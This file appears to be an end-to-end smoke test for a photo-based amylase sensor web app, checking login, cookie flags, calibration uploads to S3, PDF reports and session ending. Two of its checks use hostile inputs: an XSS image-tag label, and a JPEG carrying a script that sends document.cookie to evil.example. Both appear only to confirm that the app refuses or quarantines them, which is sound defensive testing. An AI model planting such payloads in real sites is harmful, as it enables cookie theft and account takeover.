import { PDFDocument } from 'pdf-lib';
import { MEASURE_COUNT } from '../../../src/analysis/blank-comparison';
import { sessionCookieName } from '../../../src/auth/session-token';
import { computeTotpCode } from '../../../src/auth/totp';
import { DEVICE_COOKIE } from '../../../src/security/device-access';
import {
  DOWNLOAD_URL_SECONDS,
  type PhotoInput,
  type PhotoSummary,
  type RecordedPhoto,
  type ReportDownload,
  type SessionState,
} from '../../../src/sessions/session-service';
import { expectTemporaryLink, readJson, send } from '../browser';
import { prerequisites, type SmokeContext } from '../context';
import { OVEREXPOSED_WHITE, photoRequest } from '../fixtures';
import { expect } from '../runner';

const UPLOAD_SECONDS = 60;

const recordPhoto = async (ctx: SmokeContext, body: PhotoInput): Promise<RecordedPhoto> => {
  const recorded = await ctx.browser.json<RecordedPhoto>('POST', 'api/session/photos', 201, body);
  ctx.state.photosRecorded += 1;
  return recorded;
};

const putFiles = async (
  recorded: RecordedPhoto,
  original: Uint8Array<ArrayBuffer>,
  preview: Uint8Array<ArrayBuffer>,
): Promise<void> => {
  for (const [target, body] of [
    [recorded.uploads.original, original],
    [recorded.uploads.preview, preview],
  ] as const) {
    const response = await send(
      target.url,
      { method: 'PUT', headers: { 'Content-Type': target.contentType }, body },
      UPLOAD_SECONDS,
    );
    expect(response.ok, `S3 upload failed with ${String(response.status)}`);
  }
};

const uploadPhoto = async (ctx: SmokeContext, recorded: RecordedPhoto): Promise<void> => {
  await putFiles(recorded, ctx.jpeg, ctx.jpeg);
  const completed = await ctx.browser.json<{ photo: PhotoSummary }>(
    'POST',
    `api/session/photos/${recorded.photo.photoId}/complete`,
    200,
    {},
  );
  expect(completed.photo.uploaded, 'upload was not confirmed');
  expect(
    completed.photo.scan?.status === 'clean',
    `scan status ${String(completed.photo.scan?.status)}`,
  );
};

/** Sign-in and one complete experiment: white, blank, samples, quarantine, finish. */
export const experimentChecks = async (ctx: SmokeContext): Promise<void> => {
  const { runner, browser, state, jpeg } = ctx;
  const needs = prerequisites(state);

  await runner.check(
    `Login starts a ${String(ctx.sessionMinutes)}-minute session with locked-down cookies`,
    async () => {
      const currentStep = Math.floor(Date.now() / 30_000);
      if (ctx.totpSecret !== undefined) {
        const challenge = await browser.json<{ mfaRequired?: boolean }>('POST', 'api/login', 401, {
          username: ctx.username,
          password: ctx.password,
          timeZone: 'Asia/Kolkata',
        });
        expect(challenge.mfaRequired === true, 'password login did not ask for 2FA');
      }
      const login = await browser.json<{ sessionId: string; expiresAt: string }>(
        'POST',
        'api/login',
        200,
        {
          username: ctx.username,
          password: ctx.password,
          ...(ctx.totpSecret === undefined
            ? {}
            : { totpCode: computeTotpCode(ctx.totpSecret, currentStep) }),
          timeZone: 'Asia/Kolkata',
        },
      );
      state.sessionId = login.sessionId;
      state.sessionIds.push(login.sessionId);
      // Allows this computer's clock to be up to half a minute behind the server's.
      const minutes = (Date.parse(login.expiresAt) - Date.now()) / 60_000;
      expect(
        minutes > ctx.sessionMinutes - 2 && minutes <= ctx.sessionMinutes + 0.5,
        `session lasts ${minutes.toFixed(1)} minutes`,
      );
      const cookieName = sessionCookieName(ctx.basePath);
      const session = browser.lastSetCookie(cookieName);
      const device = browser.lastSetCookie(DEVICE_COOKIE);
      for (const flag of ['HttpOnly', 'Secure', 'SameSite=Strict', `Path=${ctx.basePath};`]) {
        expect(
          session?.includes(flag) === true,
          `session cookie lacks ${flag}: ${String(session)}`,
        );
      }
      for (const flag of ['HttpOnly', 'Secure', 'SameSite=Lax', 'Path=/;']) {
        expect(device?.includes(flag) === true, `device cookie lacks ${flag}: ${String(device)}`);
      }
      return `session ${login.sessionId}`;
    },
  );

  await runner.check(
    'Signed in, the experiment page opens and the sign-in page is skipped',
    async () => {
      const experiment = await browser.request('GET', 'experiment');
      const html = await experiment.text();
      expect(
        experiment.status === 200 && html.includes('data-page="experiment"'),
        `experiment page returned ${String(experiment.status)}`,
      );
      const login = await browser.request('GET', '');
      expect(
        login.status === 302 && login.headers.get('location') === `${ctx.basePath}experiment`,
        `sign-in page returned ${String(login.status)}`,
      );
      return undefined;
    },
    needs.signedIn,
  );

  await runner.check(
    'An overexposed white photo fails calibration with a warning',
    async () => {
      const recorded = await recordPhoto(
        ctx,
        photoRequest('white', jpeg.byteLength, {
          name: 'overexposed.jpg',
          source: 'upload',
          grid: OVEREXPOSED_WHITE,
        }),
      );
      expect(recorded.photo.white?.status === 'fail', 'expected the calibration to fail');
      return recorded.photo.white.issues.map((issue) => issue.code).join(', ');
    },
    needs.signedIn,
  );

  await runner.check(
    'White calibration passes, uploads to S3 and is confirmed',
    async () => {
      const recorded = await recordPhoto(ctx, photoRequest('white', jpeg.byteLength));
      expect(
        recorded.photo.white?.status === 'pass',
        `calibration status ${String(recorded.photo.white?.status)}`,
      );
      state.whiteUpload = recorded.uploads.original;
      await uploadPhoto(ctx, recorded);
      state.whitePhotoId = recorded.photo.photoId;
      const gains = recorded.photo.white.gains;
      return `gains ${gains.r.toFixed(3)}, ${gains.g.toFixed(3)}, ${gains.b.toFixed(3)}`;
    },
    needs.signedIn,
  );

  await runner.check(
    'Upload links accept only the declared size, from this app only',
    async () => {
      const target = state.whiteUpload;
      expect(target !== undefined, 'no upload link from the white calibration');
      const resized = await send(
        target.url,
        {
          method: 'PUT',
          headers: { 'Content-Type': target.contentType },
          body: jpeg.subarray(0, jpeg.byteLength - 1),
        },
        UPLOAD_SECONDS,
      );
      expect(resized.status === 403, `a wrong-size upload returned ${String(resized.status)}`);
      const preflight = (origin: string): Promise<Response> =>
        send(target.url, {
          method: 'OPTIONS',
          headers: {
            Origin: origin,
            'Access-Control-Request-Method': 'PUT',
            'Access-Control-Request-Headers': 'content-type',
          },
        });
      const own = await preflight(new URL(ctx.base).origin);
      const other = await preflight('https://abcdefghij.execute-api.us-east-1.amazonaws.com');
      expect(own.status === 200, `this app's upload preflight returned ${String(own.status)}`);
      expect(other.status === 403, `another site's preflight returned ${String(other.status)}`);
      return undefined;
    },
    needs.white,
  );

  await runner.check(
    'Blank is measured and corrected with the white gains',
    async () => {
      const recorded = await recordPhoto(ctx, photoRequest('blank', jpeg.byteLength));
      expect(
        recorded.photo.measurement?.status === 'pass',
        `blank status ${String(recorded.photo.measurement?.status)}`,
      );
      await uploadPhoto(ctx, recorded);
      state.blankUploaded = true;
      return undefined;
    },
    needs.white,
  );

  await runner.check(
    `Sample is compared with the blank on all ${String(MEASURE_COUNT)} measures; its dilution awaits the model`,
    async () => {
      const recorded = await recordPhoto(
        ctx,
        photoRequest('sample', jpeg.byteLength, {
          source: 'upload',
          sample: { label: 'Smoke sample', notes: 'automated smoke test' },
        }),
      );
      expect(
        recorded.photo.comparison?.measures.length === MEASURE_COUNT,
        'comparison is incomplete',
      );
      expect(
        recorded.photo.sample?.dilutionFactor === undefined,
        'a dilution was set without the dilution model',
      );
      await uploadPhoto(ctx, recorded);
      state.samplesUploaded += 1;
      return `best measure: ${recorded.photo.comparison.measures[0]?.label ?? '?'}`;
    },
    needs.blank,
  );

  await runner.check(
    'Sample details carrying script are refused',
    async () => {
      const response = await browser.request(
        'POST',
        'api/session/photos',
        photoRequest('sample', jpeg.byteLength, {
          name: 'bad.jpg',
          source: 'upload',
          sample: { label: '<img src=x onerror=alert(1)>', notes: '' },
        }),
      );
      const text = await response.text();
      expect(
        (response.status === 400 && text.includes('not allowed')) || response.status === 403,
        `unsafe label returned ${String(response.status)} ${text.slice(0, 120)}`,
      );
      return response.status === 403 ? 'refused by the AWS WAF' : 'refused by the app';
    },
    needs.blank,
  );

  await runner.check(
    'A photo hiding a script is quarantined in S3 and the user is warned about a lock-out',
    async () => {
      const payload = new Uint8Array([
        ...jpeg,
        ...new TextEncoder().encode(
          '<script>fetch("https://evil.example/?"+document.cookie)</script>',
        ),
      ]);
      const recorded = await recordPhoto(
        ctx,
        photoRequest('sample', payload.byteLength, {
          name: 'holiday.jpg',
          source: 'upload',
          sample: { label: 'Smoke unsafe file', notes: '' },
        }),
      );
      state.quarantinedPhotoId = recorded.photo.photoId;
      await putFiles(recorded, payload, jpeg);
      const response = await browser.request(
        'POST',
        `api/session/photos/${recorded.photo.photoId}/complete`,
        {},
      );
      const body = await readJson<{ error?: string; quarantined?: boolean; blocked?: boolean }>(
        response,
        'completing the unsafe upload',
      );
      expect(
        response.status === 422 && body.quarantined === true && body.blocked === false,
        `unsafe upload returned ${String(response.status)} ${JSON.stringify(body)}`,
      );
      expect(
        (body.error ?? '').includes('contains script code') &&
          (body.error ?? '').includes('may lock you out'),
        `warning was ${String(body.error)}`,
      );
      const id = String(state.sessionId);
      const quarantined = await ctx.aws.listKeys(`quarantine/${id}/${recorded.photo.photoId}/`);
      const original = await ctx.aws.listKeys(
        `sessions/${id}/photos/${recorded.photo.photoId}/original`,
      );
      const verified = await ctx.aws.listKeys(`sessions/${id}/verified/${recorded.photo.photoId}/`);
      expect(
        ['original.jpg', 'preview.jpg', 'scan.json'].every((name) =>
          quarantined.some((key) => key.endsWith(`/${name}`)),
        ),
        `quarantine folder holds ${quarantined.join(', ')}`,
      );
      expect(
        original.length === 0 && verified.length === 0,
        'the unsafe original is still in the session folder',
      );
      const device = await ctx.aws.deviceItem(browser.deviceId);
      expect(device?.maliciousUploads === 1, `device strikes ${String(device?.maliciousUploads)}`);
      return body.error;
    },
    needs.blank,
  );

  await runner.check(
    'Session state lists the white, blank and sample, without the quarantined photo',
    async () => {
      const current = await browser.json<SessionState>('GET', 'api/session', 200);
      expect(
        current.white?.uploaded === true &&
          current.blank?.uploaded === true &&
          current.samples.length === state.samplesUploaded &&
          current.samples.every((sample) => sample.photoId !== state.quarantinedPhotoId),
        'state is incomplete or includes the quarantined photo',
      );
      return undefined;
    },
    needs.sample,
  );

  await runner.check(
    'Finishing gives a temporary PDF link named with the experiment number and ends the experiment on the server',
    async () => {
      const cookieName = sessionCookieName(ctx.basePath);
      const oldCookie = browser.cookie(cookieName);
      const report = await browser.json<ReportDownload>('POST', 'api/session/finish', 200, {});
      state.finished = true;
      const lifetime = await expectTemporaryLink(report.reportUrl, DOWNLOAD_URL_SECONDS);
      const download = await send(report.reportUrl, {}, UPLOAD_SECONDS);
      expect(
        download.status === 200 && download.headers.get('content-type') === 'application/pdf',
        `the PDF download returned ${String(download.status)} ${String(download.headers.get('content-type'))}`,
      );
      const bytes = new Uint8Array(await download.arrayBuffer());
      const pdf = await PDFDocument.load(bytes);
      expect(
        /-\d{8}\.pdf$/.test(report.fileName) &&
          /^Amylase Sensor experiment No\. \d{8}$/.test(pdf.getTitle() ?? ''),
        `file ${report.fileName}, title ${String(pdf.getTitle())}`,
      );
      expect(
        (await browser.request('GET', 'api/session')).status === 401,
        'the browser is still signed in after finishing',
      );
      expect(oldCookie !== undefined, 'there was no sign-in cookie to replay');
      const replay = await send(new URL('api/session', ctx.base), {
        headers: { Cookie: `${cookieName}=${oldCookie}` },
        redirect: 'manual',
      });
      expect(
        replay.status === 401,
        `the old sign-in cookie still works after finishing (${String(replay.status)})`,
      );
      return `${report.fileName}: ${String(pdf.getPageCount())} pages, ${(bytes.byteLength / 1024).toFixed(0)} KB; link lasts ${String(lifetime / 60)} min`;
    },
    needs.sample,
  );

  await runner.check(
    'All experiment data is in DynamoDB and S3 under the experiment ID',
    async () => {
      const id = String(state.sessionId);
      const items = await ctx.aws.sessionItems(id);
      const keys = await ctx.aws.listKeys(`sessions/${id}/`);
      const expected = 1 + state.photosRecorded;
      expect(
        items.length === expected,
        `expected ${String(expected)} DynamoDB items (the experiment and ${String(state.photosRecorded)} photos), found ${String(items.length)}`,
      );
      expect(
        keys.some((key) => key.endsWith('report.pdf')) &&
          keys.some((key) => key.endsWith('session.json')),
        'report or snapshot missing in S3',
      );
      return `${String(items.length)} DynamoDB items, ${String(keys.length)} S3 objects`;
    },
    needs.finished,
  );
};
